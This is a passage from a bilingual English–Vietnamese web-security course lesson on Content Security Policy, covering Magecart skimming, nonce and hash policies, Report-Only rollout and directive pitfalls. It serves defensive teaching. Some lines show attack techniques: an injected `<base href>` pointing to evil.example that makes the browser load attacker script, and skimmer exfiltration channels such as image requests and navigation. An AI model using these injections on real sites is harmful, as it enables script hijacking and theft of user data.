  <li><strong>British Airways / Magecart web skimming (August–September 2018):</strong> attackers compromised a script loaded on British Airways&#39; payment flow (injecting a compact 22-line JavaScript skimmer into the hosted Modernizr script) that silently harvested payment card details from hundreds of thousands of customers and sent them via browser requests to an attacker-controlled lookalike domain (<code>baways.com</code>). The UK data protection regulator (ICO) issued a major fine in 2020. <strong>The honest CSP &amp; SRI takeaway:</strong> because the modified script still lived on a trusted origin, CSP alone did <em>not</em> stop it from executing, and CSP cannot block every exfiltration channel (for example, a skimmer can still leak data via top-level navigation like <code>location.href = ...</code>, or via <code>new Image().src</code> / cross-origin form POST if <code>img-src</code> or <code>form-action</code> is loose). Tight <code>connect-src</code> + <code>img-src</code> + <code>form-action</code> policies reduce exfiltration paths and help detect attempts via <code>fetch</code>/<code>XHR</code>, images, and forms through CSP violation reports — while the <strong>root defence</strong> against Magecart-style tampering is pinning third-party scripts with <strong>Subresource Integrity (<code>integrity="..."</code> / SRI)</strong> or self-hosting and tightly controlling script integrity on payment pages.</li>
  <li><strong>Widespread host-allowlist CSP bypasses (Weichselbaum et al., Google, ACM CCS 2016 — <em>"CSP Is Dead, Long Live CSP!"</em>):</strong> a large-scale empirical audit demonstrated that host-allowlist CSPs across major websites routinely collapsed against JSONP and hosted-library gadgets on trusted domains, establishing <strong>Strict CSP</strong> (<code>'nonce-...'</code> / <code>'sha256-...'</code> + <code>'strict-dynamic'</code> + <code>object-src 'none'</code> + <code>base-uri 'none'</code>) as the modern industry benchmark.</li>
</ul>

<div class="note-ct">
  <p><strong>Two real lessons from a real student production project (same lessons apply to your own VPS stack):</strong></p>
  <p><strong>1. Upload Content-Type incident (14/11/2026):</strong> during a security review (reproduced on a local MinIO lab, with no exploitation observed in production), two presigned upload flows to Cloudflare R2 signed whatever <code>Content-Type</code> the client declared without passing through <code>assertSafeUploadType</code> — allowing active HTML, SVG, or JavaScript files to be uploaded to the shared media bucket. <strong>Why this matters directly for CSP:</strong> if your CSP uses a host allowlist that trusts your media domain or <code>'self'</code> in <code>script-src</code>, a single user-uploaded JavaScript/HTML/SVG file turns your own trusted domain into a CSP bypass! Fixing upload <code>Content-Type</code> to <code>application/octet-stream</code> (see <a href="/courses/web-security/learn?lessonSlug=sec-6-2-upload">Lesson 6.2</a> and <a href="/courses/object-storage">Object Storage</a>), serving user uploads from an isolated sandbox domain, AND adopting Nonce-based Strict CSP eliminate the gap from both sides.</p>
  <p><strong>2. Third-party API proxy lesson (02/07/2026):</strong> a GIF picker originally called GIPHY directly from the browser using a build-time <code>NEXT_PUBLIC_GIPHY_API_KEY</code> and broke when the key was missing or revoked. Moving browser-facing third-party API calls behind a backend proxy route (<code>/api/v1/gifs</code>) solved two security problems at once: it kept the API key safely on the server (see <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Lesson 7.4</a>) AND meant the browser no longer needed to open <code>connect-src</code> to external third-party domains — keeping <code>connect-src 'self'</code> razor-tight!</p>
</div>

<h4>How CSP connects to the rest of Chapter 2 and the course</h4>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Primary XSS Prevention (Lessons 2.1 – 2.3)</div><div class="lz-nsub">Output encoding (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">2.1</a>), safe React/Next.js (<a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">2.2</a>), and DOMPurify/<code>sanitize-html</code> (<a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">2.3</a>) prevent XSS bugs from existing in the first place.</div></div></div>
  <div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">This lesson — Strict CSP &amp; Report-Only (Lesson 2.4)</div><div class="lz-nsub">Browser-enforced second line: nonces/hashes + <code>'strict-dynamic'</code>, Trusted Types, violation reporting, and phased rollout.</div></div></div>
  <div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Chapter 2 Lab &amp; Project Milestone 2 (Lesson 2.5)</div><div class="lz-nsub">Put encoding, sanitisation, and Strict CSP together on a hands-on vulnerable app in <a href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">Lesson 2.5</a>.</div></div></div>
  <div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Related Headers, Cookies &amp; Monitoring</div><div class="lz-nsub">Clickjacking &amp; <code>frame-ancestors</code> (<a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">5.3</a>), HSTS / <code>nosniff</code> / <code>Referrer-Policy</code> (<a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">5.4</a>), <code>HttpOnly</code> cookies (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">4.2</a>), and safe security logging (<a href="/courses/web-security/learn?lessonSlug=sec-9-1-log">9.1</a>).</div></div></div>
</div>

<h3>8. Right fix vs. fixes that look safe — but are NOT enough</h3>
<table>
  <thead>
    <tr>
      <th>Looks safe (NOT enough)</th>
      <th>Why it still fails</th>
      <th>Right fix</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>script-src 'self' 'unsafe-inline'</code></td>
      <td>Allows injected <code>&lt;script&gt;</code> tags and <code>&lt;img onerror=...&gt;</code> handlers to run freely.</td>
      <td>Remove <code>'unsafe-inline'</code>; use per-request <code>'nonce-...'</code> or static <code>'sha256-...'</code> + <code>'strict-dynamic'</code>.</td>
    </tr>
    <tr>
      <td><code>script-src 'self' https://cdn.jsdelivr.net https://*.googleapis.com</code></td>
      <td>Public CDNs host JSONP endpoints and AngularJS gadgets that execute arbitrary JS from an allowed domain.</td>
      <td>Switch to Strict CSP (<code>'nonce-...' 'strict-dynamic'</code>) instead of domain allowlists.</td>
    </tr>
    <tr>
      <td><code>default-src 'self'; script-src 'nonce-...' 'strict-dynamic'</code> (no <code>base-uri</code> / <code>object-src</code>)</td>
      <td><code>default-src</code> does NOT cover <code>base-uri</code>, allowing <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code> to hijack relative nonced scripts; missing <code>object-src 'none'</code> leaves plugin vectors.</td>
      <td>Always include explicit <code>object-src 'none'; base-uri 'none'; frame-ancestors 'none'</code>.</td>
    </tr>
    <tr>
      <td>Generating nonce once at startup or caching HTML containing nonces in nginx/CDN</td>
      <td>Every user gets the same nonce; attacker reads it once and reuses it in Stored XSS.</td>
      <td>Generate a fresh 128-bit nonce per request on dynamic uncached HTML, or use SHA-256 hashes for static cached pages.</td>
    </tr>
    <tr>
      <td>Putting CSP in <code>&lt;meta http-equiv="Content-Security-Policy"&gt;</code></td>
      <td>Does not support <code>frame-ancestors</code>, <code>report-uri</code>, <code>report-to</code>, <code>Report-Only</code>, or <code>sandbox</code>.</td>
      <td>Send CSP as an HTTP response header from Express, Next.js, Spring Boot, or nginx.</td>
    </tr>
    <tr>
      <td>Treating CSP as a replacement for escaping/sanitising</td>
      <td>CSP does not stop HTML injection (fake login forms), CSS exfiltration, or logic flaws inside trusted scripts.</td>
      <td>Always fix the root XSS with encoding/sanitising first; use CSP as defence-in-depth.</td>
    </tr>
    <tr>
      <td>Setting CSP only in <code>Report-Only</code> forever without alerts or promotion</td>
      <td>Violations are logged, yet real XSS attacks still execute completely unblocked.</td>
      <td>Triage Report-Only logs, fix app violations, promote to enforced <code>Content-Security-Policy</code>, and alert on violation spikes.</td>
    </tr>
    <tr>
      <td>Allowing third-party scripts via CSP (nonce or allowlist) on sensitive pages without SRI</td>
      <td>CSP does not detect if a trusted external script&#39;s contents are tampered with (Magecart-style supply-chain attack) — once authorised, the modified script runs freely.</td>
      <td>Pin third-party scripts with Subresource Integrity (<code>integrity="sha384-..." crossorigin="anonymous"</code>), or self-host and tightly control scripts on payment/login pages.</td>
    </tr>
  </tbody>
</table>

<h3>9. How engineering teams do this at work</h3>
<ul>
  <li><strong>One authoritative owner per route:</strong> architecture docs clearly state whether the app server (Next.js/Express/Spring) or edge proxy (nginx/Cloudflare) owns <code>Content-Security-Policy</code> so duplicate conflicting headers never break production.</li>
  <li><strong>Standardised Report-Only soaking gate:</strong> every CSP tightening PR ships in <code>Content-Security-Policy-Report-Only</code> first (staging → production for 1–2 weeks), routed to a dedicated telemetry collector (or Sentry/Datadog) with browser-extension noise filters and URL token redaction.</li>
  <li><strong>SRI or self-hosting on sensitive pages:</strong> third-party scripts loaded on payment, login, or admin pages must carry Subresource Integrity (<code>integrity=</code>) hashes — or be self-hosted under strict deployment and integrity controls — because CSP alone cannot detect when a trusted script has its contents altered.</li>
  <li><strong>Anomaly alerting:</strong> sudden surges in <code>script-src</code> or <code>connect-src</code> violation reports page the on-call / AppSec channel — either a newly deployed feature forgot a nonce, or someone is actively probing/exploiting an XSS bug on production!</li>
  <li><strong>Automated CI guardrails:</strong> integration tests fetch key HTML routes (plus 404/error routes) and assert that <code>Content-Security-Policy</code> is present, contains <code>object-src 'none'</code> and <code>base-uri 'none'</code>, never contains standalone <code>'unsafe-inline'</code> or <code>'unsafe-eval'</code>, and returns two distinct nonces across two consecutive requests.</li>
</ul>

<h3>10. What interviewers will ask</h3>
<ol>
  <li><strong>Why is a domain-allowlist CSP like <code>script-src 'self' https://ajax.googleapis.com</code> considered weak, and how does Strict CSP fix it?</strong><br><em>Short answer:</em> public CDNs and large third-party hosts contain JSONP endpoints and legacy library gadgets (like AngularJS) that attackers can load to execute arbitrary JavaScript while staying inside the allowed domain. Strict CSP replaces host allowlists with unguessable per-request <code>'nonce-...'</code> tokens (or exact <code>'sha256-...'</code> hashes) plus <code>'strict-dynamic'</code>, <code>object-src 'none'</code>, and <code>base-uri 'none'</code>.</li>
  <li><strong>Suppose a site sets <code>default-src 'self'; script-src 'nonce-xyz' 'strict-dynamic'</code>. How can an attacker with HTML injection STILL bypass it?</strong><br><em>Short answer:</em> <code>default-src</code> does not cover <code>base-uri</code>. The attacker injects <code>&lt;base href=&quot;https://evil.example/&quot;&gt;</code> before the site&#39;s own relative <code>&lt;script src="/app.js" nonce="xyz"&gt;</code>. Because the script tag still has the valid nonce, the browser fetches and executes <code>https://evil.example/app.js</code>! Fix: always set <code>base-uri 'none'</code> (and <code>object-src 'none'</code>).</li>
  <li><strong>How would you roll out Strict CSP on an existing legacy production web app without breaking users?</strong><br><em>Short answer:</em> Never start with enforced blocking. Audit and remove inline handlers/<code>eval</code>, ship the target policy in <code>Content-Security-Policy-Report-Only</code> with <code>report-to</code>/<code>report-uri</code> + <code>'report-sample'</code>, filter browser-extension noise, fix actionable app violations until clean, enforce a baseline while testing Strict Nonce/Hash in parallel <code>Report-Only</code>, then promote to enforced <code>Content-Security-Policy</code> with CI regression tests.</li>
  <li><strong>When should you use a CSP nonce versus a CSP hash, and why is caching HTML with a nonce dangerous?</strong><br><em>Short answer:</em> Use a <strong>nonce</strong> (128-bit random, fresh per HTTP response) for dynamic SSR pages that are never shared-cached; use a <strong>hash</strong> (<code>'sha256-...'</code>) for static/SSG pages cached by nginx or a CDN. Caching an HTML page with a nonce gives every visitor the same nonce, allowing an attacker to read it from their own response and reuse it inside a Stored XSS payload.</li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run Demos 1, 2, and 3 on your machine and read every line of output:<br><code>node chay/sec-2-4-csp/01-lo-hong-csp-yeu-va-bo-qua.mjs</code><br><code>node chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code><br><code>node chay/sec-2-4-csp/03-report-only-va-trien-khai-dan.mjs</code></li>
    <li>In <code>chay/sec-2-4-csp/02-strict-csp-nonce-va-hash.mjs</code>, inspect <code>buildStrictNonceCsp()</code> and verify why <code>/static/legacy.js</code> was blocked in Part A and why adding one trailing space broke the SHA-256 hash in Part B.</li>
    <li>Run the regression suite: <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> (confirm <code>tests 6</code>, <code>pass 6</code>, <code>fail 0</code>).</li>
    <li>Open <code>chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> and add <strong>Test #7</strong> using <code>buildStrictNonceCsp()</code> and <code>evaluateCsp()</code> with <code>kind: 'connect'</code> to prove that: (a) <code>fetch</code> to <code>https://labflow.local</code> (<code>pageOrigin === origin</code>) is <strong>allowed</strong>, while (b) exfiltration to <code>https://baways.example</code> is <strong>blocked</strong> by <code>connect-src 'self'</code>. Re-run <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code>.</li>
  </ol>
  <p><strong>Done when:</strong> <code>node --test chay/sec-2-4-csp/04-test-hoi-quy-csp.mjs</code> prints <code>tests 7</code>, <code>pass 7</code>, <code>fail 0</code>, and you can explain in one sentence why <code>default-src 'self'</code> alone does not stop a <code>&lt;base&gt;</code> hijack.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Content Security Policy (CSP)</span><span class="v">An HTTP response header that instructs the browser which origins, nonces, or hashes are allowed to execute scripts or load resources.</span></div>
  <div class="kv"><span class="k">Strict CSP</span><span class="v">Modern CSP design using per-request nonces or script hashes plus <code>'strict-dynamic'</code>, <code>object-src 'none'</code>, and <code>base-uri 'none'</code> instead of brittle domain allowlists.</span></div>
  <div class="kv"><span class="k">Nonce</span><span class="v">A cryptographically random, single-use token (≥ 128 bits) generated freshly per HTTP response to authorise trusted <code>&lt;script&gt;</code> tags.</span></div>
  <div class="kv"><span class="k">Script Hash (<code>sha256-...</code>)</span><span class="v">Base64-encoded cryptographic digest of an inline script&#39;s exact UTF-8 bytes, ideal for static/cached HTML pages.</span></div>
  <div class="kv"><span class="k">'strict-dynamic'</span><span class="v">CSP Level 3 keyword that propagates trust from a nonced/hashed script to child scripts it dynamically creates, while ignoring host allowlists and <code>'self'</code>.</span></div>
  <div class="kv"><span class="k">Report-Only mode</span><span class="v"><code>Content-Security-Policy-Report-Only</code> header that logs and reports policy violations without blocking resources, enabling safe phased rollouts.</span></div>
  <div class="kv"><span class="k">Trusted Types</span><span class="v">Browser-enforced CSP mechanism (<code>require-trusted-types-for 'script'</code>) requiring dangerous DOM sinks like <code>innerHTML</code> to receive policy-approved objects instead of raw strings.</span></div>
  <div class="kv"><span class="k">Subresource Integrity (SRI)</span><span class="v">HTML <code>integrity="sha384-..."</code> attribute verifying that a fetched third-party script or stylesheet has not been tampered with — complements CSP, which does not check remote file integrity.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>CSP is a <strong>browser-enforced second line of defence</strong> against XSS (CWE-79 / A05:2025 Injection) — it never replaces output encoding or HTML sanitisation, but contains the blast radius when a bug slips through.</li>
  <li>Host-allowlist CSPs are routinely bypassed via JSONP endpoints, CDN library gadgets, or unsafe user uploads on <code>'self'</code>; always aim for <strong>Strict CSP</strong> (<code>'nonce-...'</code> or <code>'sha256-...'</code> + <code>'strict-dynamic'</code>).</li>
  <li>Always declare <code>object-src 'none'</code>, <code>base-uri 'none'</code>, and <code>frame-ancestors 'none'</code> explicitly because <code>default-src</code> does <strong>not</strong> cover <code>base-uri</code>, <code>form-action</code>, or <code>frame-ancestors</code>.</li>
  <li>Generate a fresh ≥ 128-bit cryptographic nonce on <strong>every</strong> dynamic HTML response (never cache nonced HTML on nginx/CDN); use SHA-256 hashes for static cached pages.</li>
  <li>Roll out CSP in phases using <code>Content-Security-Policy-Report-Only</code> + <code>report-to</code>/<code>report-uri</code>, filter browser-extension noise, harden your collector endpoint, and only flip to Enforce once actionable app bugs reach zero.</li>
  <li>Lock your CSP invariants in automated CI tests, pair CSP with <strong>Trusted Types</strong> and tight <code>connect-src</code> / <code>img-src</code> / <code>form-action</code> to reduce and detect exfiltration, and protect third-party scripts on sensitive pages with <strong>SRI</strong> or self-hosting.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Content Security Policy Cheat Sheet</span><span class="lc-sub">Production-ready Strict CSP recipes, directive pitfalls, nonce/hash guidance, and phased rollout checklist.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN Web Docs — Content Security Policy (CSP)</span><span class="lc-sub">Complete directive reference, browser evaluation semantics, Report-Only mode, and Reporting-Endpoints examples.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/cross-site-scripting/content-security-policy" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — Content Security Policy</span><span class="lc-sub">Attacker-perspective walkthrough of how misconfigured CSP headers get bypassed and interactive browser labs.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">
  <span class="lc-ico">🧼</span>
  <span class="lc-body"><span class="lc-title">Previous lesson: 2.3 — Sanitising HTML and Markdown</span><span class="lc-sub">Review DOMPurify, sanitize-html, mXSS, and why sanitisation + CSP work together as layered defence.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-2-5-lab">
  <span class="lc-ico">🛠️</span>
  <span class="lc-body"><span class="lc-title">Next lesson: 2.5 — Chapter 2 Lab &amp; Project Milestone 2</span><span class="lc-sub">Apply context encoding, sanitisation, and Strict CSP together on a real vulnerable app and your course project.</span></span>
</a>
</div>

<div class="ml-vi">
<span class="eyebrow">Chương 2 · Bài 2.4 · Cross-site scripting (XSS)</span>
<h2>Content Security Policy là dây an toàn vẫn giữ chặt khi một lỗ hổng XSS lọt qua phòng tuyến đầu</h2>
<p class="lead">Qua <a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a> và <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>, bạn đã dựng xong bức tường chính chống XSS: thoát ký tự theo ngữ cảnh (context-aware output encoding), render an toàn trong React/Next.js và làm sạch HTML theo danh sách trắng (allowlist). Thế nhưng trên hệ thống chạy thật, chỉ cần một chỗ quên bọc <code>dangerouslySetInnerHTML</code>, một phiên bản thư viện sanitise cũ dính mXSS, hay một đường tải tệp cấu hình nhầm là mã độc vẫn có thể chui xuống trình duyệt. <strong>Content Security Policy (CSP — Chính sách Bảo mật Nội dung)</strong> là lớp phòng thủ thứ hai do chính trình duyệt thực thi (giảm thiểu <strong>CWE-79</strong> thuộc <strong>A05:2025 Injection</strong>, trước là <strong>A03:2021 Injection</strong>; còn thiếu hoặc cấu hình CSP sai nằm ở <strong>A02:2025 Security Misconfiguration</strong>, trước là <strong>A05:2021</strong>). Trong bài này, bạn sẽ hiểu CSP từ con số 0, biết vì sao CSP liệt kê tên miền dễ bị vượt qua, tự xây <strong>Strict CSP</strong> (CSP chặt) bằng <strong>nonce</strong> (số dùng một lần), <strong>hash</strong> (mã băm) và <code>'strict-dynamic'</code>, khoá hố DOM XSS bằng <strong>Trusted Types</strong>, và triển khai dần bằng chế độ <strong>Report-Only</strong> (chỉ báo cáo) mà không làm sập web đang chạy.</p>

<div class="callout warn"><strong>Luật đạo đức trước tiên:</strong> mọi kịch bản mô phỏng tấn công, thử vượt CSP và kiểm thử trong bài này chỉ chạy trên các script Node.js cục bộ ngay trên máy của bạn (hoặc máy chủ thử cục bộ gắn vào <code>127.0.0.1</code>). Tuyệt đối không thử payload lên cổng thông tin trường, đồ án của nhóm khác hay bất kỳ trang web bên ngoài nào khi chưa có sự cho phép rõ ràng bằng văn bản.</div>

<h3>1. CSP là gì? Lớp dây an toàn thứ hai khi XSS lọt qua phòng tuyến đầu</h3>
<p>Hãy tưởng tượng toà nhà phòng lab đại học có bảng thông báo hành lang. Việc thoát ký tự và làm sạch HTML giống như nhân viên lễ tân duyệt tờ giấy trước khi ghim lên bảng. Còn <strong>Content Security Policy (CSP — Chính sách Bảo mật Nội dung)</strong> là một quy tắc hoàn toàn độc lập được giao thẳng cho bác bảo vệ đứng trong phòng (chính là trình duyệt web của người dùng): <em>"Ngay cả khi kẻ xấu lén dán được một tờ lệnh lên bảng, TUYỆT ĐỐI KHÔNG làm theo lệnh nào nếu tờ đó không đóng đúng con dấu mật mã duy nhất của hôm nay từ ban quản lý lab — và không được gửi bất kỳ thiết bị nào ra ngoài toà nhà."</em></p>
<p>Về mặt kỹ thuật, CSP là một <strong>HTTP response header</strong> (tiêu đề phản hồi HTTP) mang tên <code>Content-Security-Policy</code> do máy chủ của bạn (Express, Next.js, Spring Boot hay nginx) gửi kèm trang HTML. Trình duyệt đọc header này và cưỡng chế nghiêm ngặt: đoạn JavaScript nào được phép chạy, <strong>origin</strong> (nguồn — được định nghĩa là bộ ba <code>scheme + host + port</code>, ví dụ <code>https://app.example.com:443</code>; chỉ cần đổi giao thức, tên miền hoặc cổng là thành origin khác) nào được phép tải CSS, ảnh, phông chữ, khung nhúng (<code>iframe</code>), và mã JavaScript chỉ được phép gọi <code>fetch</code>, <code>XMLHttpRequest</code> hay <code>WebSocket</code> tới những địa chỉ nào.</p>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">Tầng 1 · Encode</span><span class="lz-v">Mã hoá đầu ra theo ngữ cảnh &amp; cơ chế tự thoát ký tự của React (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Bài 2.1</a>, <a href="/courses/web-security/learn?lessonSlug=sec-2-2-react">Bài 2.2</a>) chặn dữ liệu chữ biến thành thẻ HTML hoặc URL độc.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 2 · Sanitise</span><span class="lz-v">Trình phân tích HTML5 + danh sách trắng (DOMPurify / <code>sanitize-html</code>, <a href="/courses/web-security/learn?lessonSlug=sec-2-3-sanitize">Bài 2.3</a>) gọt sạch mã độc khi bắt buộc cho người dùng soạn văn bản định dạng hoặc Markdown.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 3 · Strict CSP</span><span class="lz-v">Header phản hồi HTTP lệnh cho trình duyệt <strong>chỉ</strong> chạy các thẻ script mang <code>nonce</code> sinh mới theo từng request hoặc mã băm <code>sha256</code> khớp từng byte — vô hiệu hoá script nội tuyến, <code>onerror=</code> và script ngoài bị chèn.</span></div>
  <div class="lz-layer"><span class="lz-k">Tầng 4 · Trusted Types + HttpOnly</span><span class="lz-v"><code>require-trusted-types-for 'script'</code> chặn chuỗi thô chui vào các hố DOM nguy hiểm, còn cookie <code>HttpOnly</code> (<a href="/courses/web-security/learn?lessonSlug=sec-4-2-phien">Bài 4.2</a>) hạn chế mất phiên nếu có lỗ nào vẫn lọt.</span></div>
</div>

<h4>Các chỉ thị (directive) CSP cốt lõi bạn bắt buộc phải nắm</h4>
<p>Một header CSP là danh sách các <strong>directive</strong> (chỉ thị) ngăn cách bằng dấu chấm phẩy (<code>;</code>). Bên trong mỗi chỉ thị, các nguồn được phép ngăn cách nhau bằng dấu cách:</p>

<table>
  <thead>
    <tr>
      <th>Chỉ thị (Directive)</th>
      <th>Kiểm soát thứ gì</th>
      <th>Giá trị khởi đầu khuyên dùng</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><code>default-src</code></td>
      <td>Luật dự phòng (fallback) cho các chỉ thị tải tài nguyên (<em>fetch directives</em> như <code>script-src</code>, <code>style-src</code>, <code>img-src</code>, <code>font-src</code>, <code>connect-src</code>, <code>object-src</code>, <code>frame-src</code>…) khi bạn không khai báo riêng chúng.</td>
      <td><code>default-src 'self'</code> (hoặc <code>'none'</code> cho trang/API siêu chặt).</td>
    </tr>
    <tr>
      <td><code>script-src</code></td>
      <td>JavaScript được tải từ đâu, có cho chạy script nội tuyến (inline) hay <code>eval()</code> không. CSP Level 3 tách nhỏ thêm <code>script-src-elem</code> (thẻ <code>&lt;script&gt;</code>) và <code>script-src-attr</code> (thuộc tính <code>onclick=</code>).</td>
      <td><code>script-src 'nonce-...' 'strict-dynamic'</code> (hoặc <code>'sha256-...'</code> cho trang tĩnh).</td>
    </tr>
    <tr>
      <td><code>object-src</code></td>
      <td>Các plugin nhúng đời cũ (<code>&lt;object&gt;</code>, <code>&lt;embed&gt;</code>, <code>&lt;applet&gt;</code>) mà kẻ xấu có thể lợi dụng để lách luật script.</td>
      <td><code>object-src 'none'</code> (luôn ghi tường minh!).</td>
    </tr>
    <tr>
      <td><code>base-uri</code></td>
      <td>Giới hạn địa chỉ cho thẻ <code>&lt;base href="..."&gt;</code>. <strong>KHÔNG kế thừa từ <code>default-src</code>!</strong></td>
      <td><code>base-uri 'none'</code> (hoặc <code>'self'</code>).</td>
    </tr>
    <tr>
      <td><code>connect-src</code></td>
      <td>Giới hạn đích đến của <code>fetch()</code>, <code>XMLHttpRequest</code>, <code>WebSocket</code>, <code>EventSource</code> và <code>navigator.sendBeacon()</code>.</td>
      <td><code>connect-src 'self'</code> cộng đúng các tên miền API/WebSocket của bạn.</td>
    </tr>
    <tr>
      <td><code>img-src</code>, <code>style-src</code>, <code>font-src</code></td>
      <td>Nguồn được phép tải ảnh, CSS và phông chữ web.</td>
      <td><code>img-src 'self' data: https://media.yourapp.com</code>; <code>style-src 'self' 'nonce-...'</code> (xem lưu ý style nội tuyến bên dưới); tránh dùng <code>*</code>.</td>
    </tr>
    <tr>
      <td><code>form-action</code></td>
      <td>Giới hạn địa chỉ đích khi biểu mẫu <code>&lt;form action="..."&gt;</code> gửi dữ liệu đi. <strong>KHÔNG kế thừa từ <code>default-src</code>!</strong></td>
      <td><code>form-action 'self'</code> (chỉ thêm cổng thanh toán nếu form POST thẳng sang đó).</td>
    </tr>
    <tr>
      <td><code>frame-ancestors</code></td>
      <td>Trang nào được phép nhúng web của bạn vào <code>&lt;iframe&gt;</code> (chống Clickjacking, thay thế <code>X-Frame-Options</code> — học sâu ở <a href="/courses/web-security/learn?lessonSlug=sec-5-3-clickjacking">Bài 5.3</a>). <strong>KHÔNG kế thừa từ <code>default-src</code>!</strong></td>
      <td><code>frame-ancestors 'none'</code> (hoặc <code>'self'</code>).</td>
    </tr>
    <tr>
      <td><code>upgrade-insecure-requests</code></td>
      <td>Bảo trình duyệt tự nâng mọi đường link tài nguyên <code>http://</code> trên trang lên <code>https://</code>.</td>
      <td>Bật trên web production chạy HTTPS (các header truyền tải khác như HSTS xem <a href="/courses/web-security/learn?lessonSlug=sec-5-4-header">Bài 5.4</a>).</td>
    </tr>
  </tbody>
</table>

<p><strong>Lưu ý thực tế về <code>style-src</code> và style nội tuyến:</strong> thuộc tính <code>style={{ ... }}</code> trong React, Next.js và nhiều thư viện UI / CSS-in-JS thường tự sinh thẻ <code>&lt;style&gt;</code> hoặc thuộc tính <code>style</code> nội tuyến, nên nếu chép nguyên <code>style-src 'self'</code> giao diện rất dễ bị vỡ rồi người mới lại vội thêm bừa <code>'unsafe-inline'</code>. Rủi ro của <code>style-src</code> tuy thấp hơn <code>script-src</code> nhưng <strong>không phải bằng 0</strong> (CSS bị chèn vẫn có thể giả mạo giao diện hoặc rút dữ liệu thuộc tính qua bộ chọn CSS). Cách xử lý sạch là gắn <code>'nonce-...'</code> theo từng request cho thẻ <code>&lt;style&gt;</code> (và chuyển dần style nội tuyến ra class/CSS module); chấp nhận <code>'unsafe-inline'</code> trong <code>style-src</code> chỉ nên là bước tạm thời thực dụng <em>sau khi</em> đã khoá chặt <code>script-src</code> — tuyệt đối không bật trong <code>script-src</code>.</p>

<h4>Bốn quy tắc cú pháp CSP mà người mới cực kỳ hay vấp</h4>
<ol>
  <li><strong>Từ khoá PHẢI bọc trong dấu nháy đơn; tên miền và giao thức thì KHÔNG:</strong> hãy viết <code>'self'</code>, <code>'none'</code>, <code>'strict-dynamic'</code>, <code>'nonce-...'</code>, <code>'sha256-...'</code> CÓ dấu nháy đơn. Nếu bạn quên nháy đơn mà gõ <code>default-src self</code>, trình duyệt tưởng <code>self</code> là một tên miền thật (<code>https://self</code>) và chặn luôn chính web của bạn! Ngược lại, giao thức như <code>https:</code>, <code>data:</code> và tên miền như <code>https://media.example.com</code> thì <strong>không</strong> có dấu nháy đơn.</li>
  <li><strong><code>default-src</code> KHÔNG bao phủ tất cả:</strong> các chỉ thị không phải kiểu tải tài nguyên (non-fetch) — cụ thể là <code>base-uri</code>, <code>form-action</code>, <code>frame-ancestors</code> và <code>sandbox</code> — không bao giờ rơi về <code>default-src</code>. Luôn khai báo rõ <code>base-uri 'none'</code> và <code>frame-ancestors 'none'</code> (hoặc <code>'self'</code>).</li>
  <li><strong>Luôn gửi CSP qua HTTP header, đừng dùng thẻ <code>&lt;meta&gt;</code>:</strong> thẻ HTML <code>&lt;meta http-equiv="Content-Security-Policy"&gt;</code> không hỗ trợ <code>frame-ancestors</code>, <code>report-uri</code>, <code>report-to</code>, <code>sandbox</code>, không chạy được chế độ <code>Report-Only</code> và chỉ có tác dụng với phần HTML nằm <em>sau</em> nó.</li>
  <li><strong>Nhiều header CSP sẽ lấy GIAO (siết chặt thêm), không ghi đè nhau:</strong> nếu nginx gửi một header <code>Content-Security-Policy</code> mà Express lại gửi thêm một header nữa, trình duyệt buộc mọi tài nguyên phải thoả <strong>cả hai</strong>. Thêm header CSP thứ hai chỉ có thể làm chặt thêm, không bao giờ nới lỏng được — còn nếu cùng một chỉ thị lặp lại hai lần trong cùng một header, trình duyệt chỉ giữ bản <strong>đầu tiên</strong> và bỏ qua bản sau.</li>
</ol>

